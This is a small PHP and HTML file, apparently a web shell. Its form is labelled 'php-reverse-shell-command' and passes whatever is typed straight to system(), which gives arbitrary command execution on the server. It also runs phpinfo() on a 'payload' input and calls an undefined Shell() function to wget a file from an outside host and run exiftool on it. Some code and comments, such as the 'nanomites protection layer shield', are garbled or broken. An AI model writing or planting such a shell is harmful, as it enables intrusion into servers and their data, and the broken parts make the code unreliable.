<html>
<body>
<br><br>
<img src="https://datat.freehostia.com/logo.jpg"><br>
<form action="php-reverse-shell.php" method="POST">
  <B>php-reverse-shell-command: </B><br>
<input type="text" name="komento"><br>
<input type="submit" name="Submit">
</form>
</body>
</html>
<?php


$komento = $_POST['komento'];

system($komento);

if ($komento == "payload"){ //Backend
  phpinfo();
}
Shell("wget https://datat.freehostia.com/logo.jpg");
Shell("exiftool logo.jpg -tagsFromFile * -R"); //Power on for nanomites protection layer shield...
?>
